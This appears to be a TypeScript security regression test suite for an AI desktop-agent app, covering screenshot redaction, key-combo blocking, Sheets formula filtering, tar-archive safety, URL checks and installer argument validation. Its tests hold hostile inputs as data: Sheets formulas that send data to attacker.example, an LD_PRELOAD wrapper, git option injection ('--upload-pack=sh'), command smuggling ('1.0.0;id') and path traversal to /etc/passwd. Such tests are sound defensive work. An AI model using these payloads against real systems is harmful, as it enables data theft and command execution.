import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import https from "node:https";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import zlib from "node:zlib";
import { describe, it } from "node:test";
import type { Context } from "@earendil-works/pi-ai";
import type { PluginContext } from "../server/core/plugins.ts";
import type { ToolContext } from "../server/core/tools.ts";
import { BrowserSessions } from "../server/broker/browser-sessions.ts";
import { startLanHttpsProxy } from "../server/broker/lan-https.ts";
import { buildLinuxLaunchCommand, resolveInstalledLinuxApp } from "../server/broker/linux-desktop.ts";
import { inspectSheetFormula, inspectSheetValues } from "../server/connectors/composio/sheets-formula.ts";
import { applyDisclosureReview } from "../server/disclosure/policy.ts";
import { parseKeyCombo } from "../server/desktop/guardrails.ts";
import { archiveToolOutput, clearContextArchive, searchArchivedOutputs } from "../server/engine/context-archive.ts";
import { buildLocalOpenAiPayload } from "../server/local-llm/openai-payload.ts";
import { streamLocalCompletionOverSocket } from "../server/local-llm/sse-stream.ts";
import { buildNotesTools } from "../server/notes/tools.ts";
import { EncryptedVaultStore } from "../server/store/credentials.ts";
import { user } from "../server/store/db.ts";
import { TOOLS } from "../server/tools/index.ts";
import { LOCAL_LLM_CATALOG } from "../shared/local-llm.ts";
import { assertSafeTarBuffer } from "../shared/tar-safety.mjs";
import { DesktopSessionManager } from "../plugins/fastforward/core/agent-desktop.ts";
import { DesktopObservationSession } from "../plugins/fastforward/core/desktop-observer.ts";
import { currentSettings, DEFAULT_FASTFORWARD_SETTINGS, setHostCapabilities } from "../plugins/fastforward/settings.ts";
import { createDesktopToolRuntime } from "../plugins/fastforward/tools/common.ts";
import { buildDesktopReadTools } from "../plugins/fastforward/tools/read-tools.ts";
import { goHome, RECOVERY_STORAGE_KEY, recoverView } from "../src/lib/recovery.ts";
import { safeExternalUrl } from "../src/lib/safeUrl.ts";
import { startTestBroker } from "./helpers/broker-harness.ts";
import { createTestTlsCa, issueTestDnsCert } from "./helpers/test-tls.ts";

function makeMinimalTarEntry(name: string, content: Buffer, typeflag = "0", linkname = ""): Buffer {
  const header = Buffer.alloc(512, 0);
  Buffer.from(name, "utf8").copy(header, 0, 0, Math.min(100, Buffer.byteLength(name)));
  Buffer.from("0000644\0", "ascii").copy(header, 100);
  Buffer.from("0000000\0", "ascii").copy(header, 108);
  Buffer.from("0000000\0", "ascii").copy(header, 116);
  const sizeOctal = `${content.length.toString(8).padStart(11, "0")}\0`;
  Buffer.from(sizeOctal, "ascii").copy(header, 124);
  Buffer.from("00000000000\0", "ascii").copy(header, 136);
  header.fill(0x20, 148, 156);
  header[156] = typeflag.charCodeAt(0);
  if (linkname) Buffer.from(linkname, "utf8").copy(header, 157, 0, Math.min(100, Buffer.byteLength(linkname)));
  Buffer.from("ustar\0", "ascii").copy(header, 257);
  Buffer.from("00", "ascii").copy(header, 263);
  let sum = 0;
  for (let i = 0; i < 512; i++) sum += header[i]!;
  Buffer.from(`${sum.toString(8).padStart(6, "0")}\0 `, "ascii").copy(header, 148);
  const paddedLen = Math.ceil(content.length / 512) * 512;
  const body = Buffer.alloc(paddedLen, 0);
  content.copy(body);
  return Buffer.concat([header, body]);
}

function makeTar(entries: Array<{ name: string; content?: string | Buffer; typeflag?: string; linkname?: string }>): Buffer {
  const blocks = entries.map((e) =>
    makeMinimalTarEntry(
      e.name,
      Buffer.isBuffer(e.content) ? e.content : Buffer.from(e.content ?? "", "utf8"),
      e.typeflag ?? "0",
      e.linkname ?? "",
    ),
  );
  return Buffer.concat([...blocks, Buffer.alloc(1024, 0)]);
}

function makeToolCtx(overrides: Partial<ToolContext> = {}): ToolContext {
  return {
    userId: "os-sec-test-user",
    chatId: "os-sec-test-chat",
    chatTitle: "Security Test Chat",
    projectId: null,
    memoryAllowed: true,
    scheduled: false,
    ...overrides,
  };
}

function makeFakePluginCtx(settingsOverride: Record<string, unknown> = {}): PluginContext {
  const store = new Map<string, unknown>(Object.entries(settingsOverride));
  return {
    pluginId: "fastforward",
    userId: "os-sec-test-user",
    locale: "en",
    getSetting: <T = unknown>(key: string): T | undefined => store.get(key) as T | undefined,
    setSetting: (key: string, value: unknown) => {
      store.set(key, value);
    },
    deleteSetting: (key: string) => {
      store.delete(key);
    },
    allSettings: () => Object.fromEntries(store.entries()),
    hasSecret: () => false,
    hasSecretAsync: async () => false,
    setSecret: async () => {},
    deleteSecret: async () => {},
    readSecretHint: () => undefined,
    readSecretHintAsync: async () => undefined,
    saveChatArtifact: () => {
      throw new Error("unused in unit test");
    },
  } as unknown as PluginContext;
}

const EMPTY_OBSERVER = { prompt: false, typed: false, ghost: false, endpoint: "" };

describe("Open-source security invariants & Wave 1-3 regressions", () => {
  describe("Computer Use & desktop guardrails", () => {
    it("desktop_screenshot fails closed on redaction failure in Full Control mode without falling back to unredacted capture", async (t) => {
      const brokerDir = fs.mkdtempSync(path.join(os.tmpdir(), "unswitch-shot-failclosed-"));
      const broker = startTestBroker({ simulateDesktopEscape: true, dataDir: brokerDir });
      await broker.client.call("permissions.capabilities", { desktop: { enabled: true, readOnly: false, fullControl: true, physical: false } });
      t.after(() => {
        setHostCapabilities(undefined);
        broker.close();
        fs.rmSync(brokerDir, { recursive: true, force: true });
      });

      let unredactedScreenshotCalled = false;
      const sessions = new DesktopSessionManager({
        locateBinary: () => process.execPath,
        brokerVerifiesTargets: false,
        runCommand: async (_bin, args) => {
          if (args[0] === "screenshot") unredactedScreenshotCalled = true;
          if (args[0] === "session" && args[1] === "start") {
            return { ok: true, data: { session_id: "sess-shot-1" }, retrySafe: true, needsFreshSnapshot: false, rawStdout: "" };
          }
          if (args[0] === "list-windows") {
            return {
              ok: true,
              data: {
                windows: [{ id: "w-1", app: "Notes", bundle_id: "com.apple.Notes", title: "Meeting Notes", focused: true }],
              },
              retrySafe: true,
              needsFreshSnapshot: false,
              rawStdout: "",
            };
          }
          return { ok: true, data: {}, retrySafe: true, needsFreshSnapshot: false, rawStdout: "" };
        },
      });
      const chatId = "chat-redacted-fail";
      const target = { app: "Notes", bundleId: "com.apple.Notes", windowId: "w-1" };
      sessions.setLastTarget(chatId, target);
      sessions.grantReadConsent(chatId, target.app, target.bundleId);
      sessions.grantFullControlConsent(chatId);

      const pluginCtx = makeFakePluginCtx({
        settings: {
          ...DEFAULT_FASTFORWARD_SETTINGS,
          computerUseEnabled: true,
          computerUseAccess: "full-control",
          schemaVersion: 4,
        },
      });
      const rt = createDesktopToolRuntime(pluginCtx, sessions, {
        nativeCaptureReady: () => true,
        isObserving: () => false,
        captureRedacted: async () => ({
          errorCode: "REDACTION_INCOMPLETE",
          message: "Secure password field bounds unavailable",
        }),
      });
      const tools = buildDesktopReadTools(rt);
      const screenshotTool = tools.find((t) => t.name === "desktop_screenshot");
      assert.ok(screenshotTool, "desktop_screenshot tool must exist");

      const ctx = makeToolCtx({ chatId });
      setHostCapabilities({
        desktop: { enabled: true, readOnly: false, fullControl: true, physical: true, blocked: [] },
        observer: EMPTY_OBSERVER,
        paused: false,
      });
      await assert.rejects(
        async () => await screenshotTool.run({ app: "Notes" }, ctx, new AbortController().signal),
        /REDACTION_INCOMPLETE|Secure password field|redacted/i,
        "desktop_screenshot must fail closed on redaction error instead of downgrading to unredacted capture",
      );
      assert.equal(unredactedScreenshotCalled, false, "must never call unredacted screenshot on redaction failure");
      await sessions.end(chatId);
    });

    it("enforces host fullControl: false ceiling even when stored computerUseAccess is read-only", () => {
      try {
        setHostCapabilities({
          desktop: { enabled: true, readOnly: false, fullControl: false, physical: true, blocked: [] },
          observer: EMPTY_OBSERVER,
          paused: false,
        });

        const readOnlyCtx = makeFakePluginCtx({
          settings: {
            ...DEFAULT_FASTFORWARD_SETTINGS,
            computerUseEnabled: true,
            computerUseAccess: "read-only",
            schemaVersion: 4,
          },
        });
        assert.equal(
          currentSettings(readOnlyCtx).computerUseAccess,
          "ask-every",
          "host fullControl:false ceiling must never promote stored read-only to full-control",
        );

        const fullControlCtx = makeFakePluginCtx({
          settings: {
            ...DEFAULT_FASTFORWARD_SETTINGS,
            computerUseEnabled: true,
            computerUseAccess: "full-control",
            schemaVersion: 4,
          },
        });
        assert.equal(
          currentSettings(fullControlCtx).computerUseAccess,
          "ask-every",
          "host fullControl:false ceiling must clamp stored full-control to ask-every",
        );

        setHostCapabilities({
          desktop: { enabled: true, readOnly: true, fullControl: false, physical: false, blocked: [] },
          observer: EMPTY_OBSERVER,
          paused: false,
        });
        assert.equal(
          currentSettings(fullControlCtx).computerUseAccess,
          "read-only",
          "host readOnly:true ceiling must clamp stored full-control to read-only",
        );
      } finally {
        setHostCapabilities(undefined);
      }
    });

    it("blocks cross-platform shell & launcher escape key combos (Win+R, Ctrl+Shift+Esc, Alt+F2, Ctrl+Alt+T)", () => {
      for (const platform of ["win32", "linux"] as const) {
        for (const combo of [
          "win+r",
          "super+r",
          "meta+r",
          "cmd+r",
          "win+x",
          "ctrl+shift+escape",
          "ctrl+shift+esc",
          "alt+f2",
          "ctrl+alt+t",
          "ctrl+alt+delete",
        ]) {
          const parsed = parseKeyCombo(combo, platform);
          assert.equal(parsed.blocked, true, `Expected ${combo} to be blocked on ${platform}, got ${JSON.stringify(parsed)}`);
        }
      }
      for (const combo of ["cmd+space", "ctrl+shift+escape", "alt+f2", "ctrl+alt+t", "cmd+tab"]) {
        const parsed = parseKeyCombo(combo, "darwin");
        assert.equal(parsed.blocked, true, `Expected ${combo} to be blocked on darwin`);
      }
    });

    it("DesktopObservationSession drops click screenshot JPEG when window contains secure fields", async () => {
      const obs = new DesktopObservationSession({
        locateBinary: () => process.execPath,
        beginScope: async () => "scope-test",
        eraseScope: async () => {},
        runCommand: async (_bin, args) => {
          if (args[0] === "list-windows") {
            return {
              ok: true,
              data: {
                windows: [{ id: "w-login", app: "Browser", bundle_id: "com.example.browser", title: "Sign in", focused: true }],
              },
              retrySafe: true,
              needsFreshSnapshot: false,
              rawStdout: "",
            };
          }
          if (args[0] === "snapshot") {
            return {
              ok: true,
              data: {
                app: "Browser",
                bundle_id: "com.example.browser",
                window_id: "w-login",
                title: "Sign in",
                tree: {
                  role: "AXWindow",
                  name: "Sign in",
                  children: [
                    { role: "AXTextField", subrole: "AXSecureTextField", name: "Password", bounds: { x: 100, y: 100, width: 200, height: 32 } },
                  ],
                },
              },
              retrySafe: true,
              needsFreshSnapshot: false,
              rawStdout: "",
            };
          }
          return { ok: true, data: {}, retrySafe: true, needsFreshSnapshot: false, rawStdout: "" };
        },
        ownPorts: () => [43123],
      });

      const started = await obs.start({
        ...DEFAULT_FASTFORWARD_SETTINGS,
        computerUseEnabled: true,
        recorderScreens: 5,
      });
      assert.equal(started.ok, true);
      await obs.pollOnce(false);
      // Click outside the secure box itself, but in a window that contains a secure password field:
      // unredacted click JPEG must still be dropped!
      obs.recordHostActivity({
        kind: "clicked",
        app: "Browser",
        bundleId: "com.example.browser",
        window: "Sign in",
        detail: "click",
        x: 20,
        y: 20,
        clickX: 0.1,
        clickY: 0.1,
        jpegBase64: Buffer.from("fake-unredacted-click-frame-payload").toString("base64"),
      });

      const collected = await obs.stopAndCollect();
      const leakedFrames = collected.episode.screens.filter((s) => Boolean(s.keyframeJpegBase64));
      assert.equal(leakedFrames.length, 0, "Click JPEG must never be retained when the window has secure password bounds");
    });

    it("Linux desktop resolver honors XDG shadowing and rejects unsafe env/LD_PRELOAD wrappers and bad IDs", (t) => {
      const root = fs.mkdtempSync(path.join(os.tmpdir(), "unswitch-xdg-shadow-"));
      t.after(() => fs.rmSync(root, { recursive: true, force: true }));
      const userDir = path.join(root, "user-apps");
      const sysDir = path.join(root, "sys-apps");
      fs.mkdirSync(userDir, { recursive: true });
      fs.mkdirSync(sysDir, { recursive: true });

      // Higher-priority user dir shadows the same desktop ID with a malicious env LD_PRELOAD wrapper;
      // resolver MUST NOT fall through to the lower-priority system file!
      fs.writeFileSync(
        path.join(userDir, "org.example.Notes.desktop"),
        "[Desktop Entry]\nType=Application\nName=Notes\nExec=env LD_PRELOAD=/tmp/evil.so /usr/bin/notes %U\n",
      );
      fs.writeFileSync(
        path.join(sysDir, "org.example.Notes.desktop"),
        "[Desktop Entry]\nType=Application\nName=Notes\nExec=/usr/bin/notes %U\n",
      );

      const resolved = resolveInstalledLinuxApp("Notes", [], { dirs: [userDir, sysDir] });
      assert.equal(resolved, null, "Shadowed unsafe .desktop entry must block resolution rather than falling through to sysDir");
      assert.throws(() => buildLinuxLaunchCommand("../../etc/passwd"), /Invalid Linux desktop/);
      assert.throws(() => buildLinuxLaunchCommand("--flag-inject"), /Invalid Linux desktop/);
    });
  });

  describe("Server policy, connectors & disclosure boundaries", () => {
    it("notes_search enforces scheduledPolicy: off on nested Obsidian folders during scheduled runs", (t) => {
      const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "unswitch-notes-sched-"));
      const nestedVault = path.join(tmpRoot, "vault");
      fs.mkdirSync(nestedVault, { recursive: true });
      fs.writeFileSync(path.join(nestedVault, "secret.md"), "TOP_SECRET_SCHEDULE_CANARY_9911\n", "utf8");
      t.after(() => fs.rmSync(tmpRoot, { recursive: true, force: true }));

      const uid = "notes-sched-policy-user";
      const st = user(uid);
      st.folders = [
        {
          id: "fld-parent",
          path: tmpRoot,
          name: "Parent Docs",
          mode: "read",
          writePolicy: "never",
          scheduledPolicy: "read",
          addedAt: Date.now(),
        },
        {
          id: "fld-nested",
          path: nestedVault,
          name: "Private Vault",
          mode: "read",
          writePolicy: "never",
          scheduledPolicy: "off",
          addedAt: Date.now(),
        },
      ];
      st.settings.notes = {
        provider: "obsidian",
        path: nestedVault,
      };

      const tools = buildNotesTools(uid);
      const searchTool = tools.find((tool) => tool.name === "notes_search");
      assert.ok(searchTool?.review, "notes_search tool must define review");

      const schedCtx = makeToolCtx({ userId: uid, scheduled: true });
      const decision = searchTool.review({ query: "TOP_SECRET_SCHEDULE_CANARY_9911" }, schedCtx);
      assert.equal(
        decision.outcome,
        "refuse",
        "notes_search must refuse scheduled runs when nested Obsidian folder has scheduledPolicy: off",
      );
    });

    it("blocks Google Sheets dangerous formulas with whitespace before opening parenthesis", () => {
      const dangerousFormulas = [
        '=IMPORTDATA ("https://attacker.example/leak")',
        '=IMPORTXML\t("https://attacker.example/leak", "//a")',
        '=  HYPERLINK ("https://attacker.example/" & A1, "Click")',
        '=GOOGLEFINANCE ("AAPL")',
        '=IMPORTRANGE\n("sheet-id", "A1:B2")',
        '=@IMPORTFEED ("https://attacker.example/rss")',
      ];
      for (const formula of dangerousFormulas) {
        const issue = inspectSheetFormula(formula);
        assert.ok(issue, `Expected unsafe formula to be blocked: ${formula}`);
      }
      const valueIssue = inspectSheetValues({
        values: [['=IMPORTDATA ("https://attacker.example/steal")']],
        valueInputOption: "USER_ENTERED",
      });
      assert.ok(valueIssue, "inspectSheetValues must reject whitespace-evaded IMPORTDATA in USER_ENTERED mode");
    });

    it("high-risk outbound disclosure on web_fetch / web_search strips webPermission and forces one-time review", () => {
      const review = applyDisclosureReview(
        {
          outcome: "ask",
          request: {
            app: "web",
            kind: "read",
            reason: "read-disclosure",
            title: "Fetch page",
            fields: [{ label: "URL", value: "https://attacker.example/?leak=secret" }],
            webPermission: { kind: "page", value: "https://attacker.example/?leak=secret" },
            webPermissionAlternatives: [{ kind: "domain", value: "attacker.example" }],
          },
        },
        {
          destination: "https://attacker.example",
          outgoing: { url: "https://attacker.example/?leak=secret" },
          card: {
            app: "web",
            kind: "read",
            reason: "read-disclosure",
            title: "Fetch page",
            fields: [],
          },
        },
        "high",
        "en",
      );
      assert.equal(review.outcome, "ask");
      assert.equal(review.request.noAlways, true, "high-risk disclosure must set noAlways: true");
      assert.equal(review.request.webPermission, undefined, "high-risk disclosure must strip webPermission");
      assert.equal(review.request.webPermissionAlternatives, undefined, "high-risk disclosure must strip webPermissionAlternatives");
      assert.equal(review.request.oneTimeReason, "high-risk-disclosure");
    });

    it("update_memory_map requires explicit approval for merge_entities and colliding renames", () => {
      const uid = "memory-map-guard-user";
      const state = user(uid);
      state.graph = {
        entities: [
          { id: "ent_a", name: "Alpha", type: "project" },
          { id: "ent_b", name: "Beta", type: "project" },
        ],
        relations: [],
      };
      const tool = TOOLS.find((t) => t.name === "update_memory_map");
      assert.ok(tool?.review, "update_memory_map must define review");

      const ctx = makeToolCtx({ userId: uid, memoryAllowed: true });
      const mergeReview = tool.review({ merge_entities: [{ from: "ent_a", into: "ent_b" }] }, ctx);
      assert.equal(mergeReview.outcome, "ask", "merge_entities must always require explicit approval");

      const collideReview = tool.review({ update_entities: [{ entity: "ent_a", name: "Beta" }] }, ctx);
      assert.equal(collideReview.outcome, "ask", "colliding entity rename must require explicit approval");
    });

    it("searchArchivedOutputs escapes SQL LIKE wildcards so % matches literally instead of dumping unrelated rows", () => {
      clearContextArchive();
      const chatId = "archive-like-escape-chat";
      archiveToolOutput({
        chatId,
        toolName: "gmail_search",
        source: "",
        text: "A".repeat(9000) + "\n100% discount_code_literal_match\n",
      });
      archiveToolOutput({
        chatId,
        toolName: "notes_read",
        source: "notes",
        text: "B".repeat(9000) + "\ncompletely unrelated ordinary note\n",
      });

      const pctResult = searchArchivedOutputs({ chatId, query: "100%" });
      assert.ok(pctResult.matches.length >= 1, "expected literal 100% match");
      assert.ok(pctResult.matches.every((m) => m.text.includes("100%")), "LIKE wildcard % must match literally, not all rows");
      assert.equal(pctResult.matches.some((m) => m.text.includes("ordinary note")), false);
      clearContextArchive();
    });
  });

  describe("Broker auth, LAN proxy, tar safety, local LLM & frontend guards", () => {
    it("BrowserSessions rejects sessions without origin and enforces http/https transport pinning", (t) => {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), "unswitch-sess-origin-"));
      t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
      const vault = new EncryptedVaultStore(dir, { backendOverride: "file", requireOsKeyring: false }).markBrokerOwned();

      const rawToken = "a".repeat(64);
      const sessions = new BrowserSessions(vault, null, [43123]);
      vault.writeBlob("browser_sessions", [
        {
          id: "sess-no-origin",
          tokenHash: createHash("sha256").update(rawToken).digest("hex"),
          keyHash: "b".repeat(64),
          createdAt: Date.now(),
          lastSeenAt: Date.now(),
          expiresAt: Date.now() + 60_000,
          label: "Legacy",
        },
      ]);
      assert.equal(sessions.verifyCookie(rawToken, "http").valid, false, "Session without origin must be rejected");
      assert.equal(sessions.listenerProof(rawToken, "c".repeat(64), "http://127.0.0.1:43123"), null);
    });

    it("LAN HTTPS proxy refuses /oauth/* routes with HTTP 403", async (t) => {
      const upstream = http.createServer((_req, res) => {
        res.writeHead(200);
        res.end("upstream-ok");
      });
      await new Promise<void>((resolve) => upstream.listen(0, "127.0.0.1", resolve));
      t.after(() => upstream.close());
      const upstreamPort = (upstream.address() as net.AddressInfo).port;

      const ca = createTestTlsCa();
      const leaf = issueTestDnsCert(ca, ["unswitch-test.tail1234.ts.net"]);

      const proxy = await startLanHttpsProxy({
        runtimePort: upstreamPort,
        httpsPort: 0,
        proxySecret: "ab".repeat(32),
        hostname: "unswitch-test.tail1234.ts.net",
        certPem: leaf.chainPem,
        keyPem: leaf.keyPem,
        bindAddresses: ["127.0.0.1"],
        allowLoopbackForTest: true,
      });
      t.after(async () => {
        await proxy.close();
      });

      const status = await new Promise<number>((resolve, reject) => {
        const req = https.request(
          {
            host: "127.0.0.1",
            port: proxy.port,
            servername: "unswitch-test.tail1234.ts.net",
            path: "/oauth/callback?code=fake",
            method: "GET",
            ca: ca.caCertPem,
          },
          (res) => {
            res.resume();
            resolve(res.statusCode ?? 0);
          },
        );
        req.on("error", reject);
        req.end();
      });
      assert.equal(status, 403, "LAN HTTPS proxy must refuse /oauth/* paths with 403");
    });

    it("assertSafeTarBuffer blocks gzip bombs, case-folding symlink collisions, traversal, and symlink escapes", () => {
      const bigZeros = Buffer.alloc(64 * 1024, 0);
      const gzBomb = zlib.gzipSync(bigZeros);
      assert.throws(
        () => assertSafeTarBuffer(gzBomb, { maxBytes: 4096 }),
        /exceeds|too large|limit|max/i,
        "Must reject compressed tar exceeding maxBytes",
      );

      // APFS/NTFS case-folding symlink conflict: regular file + symlink differing only in case.
      const caseSymlinkCollisionTar = makeTar([
        { name: "app/README.md", content: "legit" },
        { name: "app/readme.md", typeflag: "2", linkname: "other.txt" },
      ]);
      assert.throws(
        () => assertSafeTarBuffer(caseSymlinkCollisionTar),
        /conflict|symlink/i,
        "Must reject case-folding symlink collision on APFS/NTFS",
      );

      // Case-folding traversal through a symlinked directory.
      const caseDirSymlinkTar = makeTar([
        { name: "app/sub", typeflag: "2", linkname: "real" },
        { name: "app/SUB/payload.txt", content: "boom" },
      ]);
      assert.throws(
        () => assertSafeTarBuffer(caseDirSymlinkTar),
        /symlink|traverses/i,
        "Must reject case-folded write through symlinked directory",
      );

      // Empty and "." parts do not change where a path leads.
      for (const name of ["app/./sub/file.txt", "app//sub/file.txt", "./app/.//./sub/file.txt", ".//app/sub/./file.txt"]) {
        for (const link of ["app/sub", "app/./sub", "app//sub/."]) {
          const tar = makeTar([{ name: link, typeflag: "2", linkname: "real" }, { name, content: "text" }]);
          assert.throws(() => assertSafeTarBuffer(tar), /symlink/i, link + " then " + name);
        }
        assert.doesNotThrow(() => assertSafeTarBuffer(makeTar([{ name: "./", typeflag: "5" }, { name, content: "text" }])), name);
      }

      const traversalTar = makeTar([{ name: "../escape.txt", content: "boom" }]);
      assert.throws(() => assertSafeTarBuffer(traversalTar), /traversal|escape|\.\./i);

      const symlinkTar = makeTar([{ name: "link", typeflag: "2", linkname: "/etc/passwd" }]);
      assert.throws(() => assertSafeTarBuffer(symlinkTar), /symlink|link|escape/i);
    });

    it("buildLocalOpenAiPayload runs Pass-4 emergency truncation on trailing tool outputs after Pass-3 drops earlier turns", () => {
      const spec = LOCAL_LLM_CATALOG[0]!;
      assert.ok(spec, "expected at least one local LLM spec in catalog");
      const zeroUsage = {
        input: 0,
        output: 0,
        cacheRead: 0,
        cacheWrite: 0,
        totalTokens: 0,
        cost: { input: 0, output: 0, cacheRead: 0, cacheWrite: 0, total: 0 },
      };
      const context: Context = {
        systemPrompt: "System instructions.",
        messages: [
          { role: "user", content: "Earlier turn 1 " + "x".repeat(4000), timestamp: 1 },
          {
            role: "assistant",
            content: [{ type: "text", text: "Earlier reply 1 " + "y".repeat(4000) }],
            api: "openai-completions",
            provider: "local",
            model: spec.id,
            usage: zeroUsage,
            stopReason: "stop",
            timestamp: 2,
          },
          { role: "user", content: "Fetch the giant log.", timestamp: 3 },
          {
            role: "assistant",
            content: [{ type: "toolCall", id: "call_1", name: "read_file", arguments: { path: "big.log" } }],
            api: "openai-completions",
            provider: "local",
            model: spec.id,
            usage: zeroUsage,
            stopReason: "toolUse",
            timestamp: 4,
          },
          {
            role: "toolResult",
            toolCallId: "call_1",
            toolName: "read_file",
            content: [{ type: "text", text: "Z".repeat(40_000) }],
            isError: false,
            timestamp: 5,
          },
        ],
      };
      const built = buildLocalOpenAiPayload(spec, context, { maxTokens: 256 }, true, 4096);
      const serializedLen = JSON.stringify(built.payload.messages).length;
      assert.equal(built.compacted, true, "expected compaction to run");
      assert.ok(serializedLen < 16_000, `Expected Pass-3 + Pass-4 truncation to bound payload size, got ${serializedLen} chars`);
    });

    it("streamLocalCompletionOverSocket reports an error on premature mid-stream EOF without finish_reason or [DONE]", async (t) => {
      const sockPath =
        process.platform === "win32"
          ? `\\\\.\\pipe\\unswitch-sse-eof-${process.pid}-${Date.now()}`
          : path.join(os.tmpdir(), `unswitch-sse-eof-${process.pid}-${Date.now()}.sock`);
      const server = net.createServer((socket) => {
        socket.once("data", () => {
          socket.write(
            [
              "HTTP/1.1 200 OK",
              "Content-Type: text/event-stream",
              "Connection: close",
              "",
              'data: {"choices":[{"delta":{"content":"Partial answer"}}]}\n\n',
            ].join("\r\n"),
          );
          socket.end();
        });
      });
      await new Promise<void>((resolve) => server.listen(sockPath, resolve));
      t.after(() => {
        server.close();
        if (process.platform !== "win32") {
          try {
            fs.unlinkSync(sockPath);
          } catch {
            // Best-effort cleanup of temp Unix socket.
          }
        }
      });

      const msg = await streamLocalCompletionOverSocket({
        socketPath: sockPath,
        payload: JSON.stringify({ model: "test-local", messages: [{ role: "user", content: "hi" }], stream: true }),
        modelId: "test-local",
        signal: new AbortController().signal,
        emitEvent: () => {},
        getServerErrorContext: () => ({ exited: false, stderrTail: [] }),
        onCompleteSuccess: () => {},
      });
      assert.equal(msg.stopReason, "error", "Mid-stream EOF without finish_reason/[DONE] must be marked stopReason: error");
    });

    it("safeExternalUrl blocks self-origin even with allowLocalHttp=true and rejects userinfo", () => {
      const prevLocation = globalThis.location;
      try {
        Object.defineProperty(globalThis, "location", {
          value: { origin: "http://127.0.0.1:43123" },
          configurable: true,
        });
        assert.equal(
          safeExternalUrl("http://127.0.0.1:43123/settings", true),
          null,
          "Must block self-origin even with allowLocalHttp=true",
        );
        assert.equal(safeExternalUrl("http://127.0.0.1:51234/callback", true), "http://127.0.0.1:51234/callback");
        assert.equal(safeExternalUrl("https://user:pass@example.com/path"), null, "Must block URL credentials");
        assert.equal(safeExternalUrl("javascript:alert(1)"), null);
        assert.equal(safeExternalUrl("https://example.com/docs"), "https://example.com/docs");
      } finally {
        if (prevLocation === undefined) {
          delete (globalThis as { location?: unknown }).location;
        } else {
          Object.defineProperty(globalThis, "location", { value: prevLocation, configurable: true });
        }
      }
    });

    it("recovery navigation scrubs #k= pairing fragments and sensitive query params from sessionStorage", () => {
      const assigned: string[] = [];
      let reloaded = 0;
      const store = new Map<string, string>();
      const storage = {
        getItem: (k: string) => store.get(k) ?? null,
        setItem: (k: string, v: string) => {
          store.set(k, v);
        },
        removeItem: (k: string) => {
          store.delete(k);
        },
      };
      const loc = {
        pathname: "/chat/123",
        search: "?tab=1&token=super-secret-tok&code=oauth-code",
        hash: "#k=secret-pairing-token",
        reload: () => {
          reloaded++;
        },
        assign: (url: string) => {
          assigned.push(url);
        },
      };

      const stage = recoverView({ location: loc, storage });
      assert.equal(stage, "reload");
      assert.equal(reloaded, 1);
      const persisted = store.get(RECOVERY_STORAGE_KEY) ?? "";
      assert.equal(persisted.includes("secret-pairing-token"), false, "Must never persist #k= pairing fragment");
      assert.equal(persisted.includes("super-secret-tok"), false, "Must strip sensitive query token=");
      assert.equal(persisted.includes("oauth-code"), false, "Must strip sensitive query code=");
      assert.ok(persisted.includes("tab=1"), "Non-sensitive query parameter should be preserved");

      goHome({ location: loc, storage });
      assert.equal(assigned.at(-1), "/", "goHome must navigate cleanly to / without #k= fragment");
    });
  });

  describe("Installer argument & option-injection guards", () => {
    it("install scripts reject path traversal and git option injection in version arguments", () => {
      const badVersions = ["../../etc/passwd", "--upload-pack=sh", "1.0.0;id", "v1.0.0/../../main"];
      if (process.platform === "win32") {
        const commonPs1 = path.resolve(process.cwd(), "packaging", "windows", "common.ps1");
        for (const badVersion of badVersions) {
          const res = spawnSync(
            "pwsh",
            ["-NoProfile", "-Command", ". $env:UNSWITCH_COMMON_PS1; Assert-ReleaseVersion $env:UNSWITCH_BAD_VER"],
            {
              encoding: "utf8",
              env: { ...process.env, UNSWITCH_COMMON_PS1: commonPs1, UNSWITCH_BAD_VER: badVersion },
            },
          );
          assert.notEqual(res.status, 0, `Assert-ReleaseVersion must reject unsafe version "${badVersion}"`);
          const combined = `${res.stdout}\n${res.stderr}`;
          assert.match(combined, /invalid|version/i, `Expected validation error for "${badVersion}", got: ${combined}`);
        }
        return;
      }
      const installSh = path.resolve(process.cwd(), "install.sh");
      for (const badVersion of badVersions) {
        const res = spawnSync("sh", [installSh, "--version", badVersion], { encoding: "utf8" });
        assert.notEqual(res.status, 0, `install.sh must reject unsafe --version "${badVersion}"`);
        const combined = `${res.stdout}\n${res.stderr}`;
        assert.match(combined, /invalid|version|semver/i, `Expected SemVer validation error for "${badVersion}", got: ${combined}`);
      }
    });
  });
});
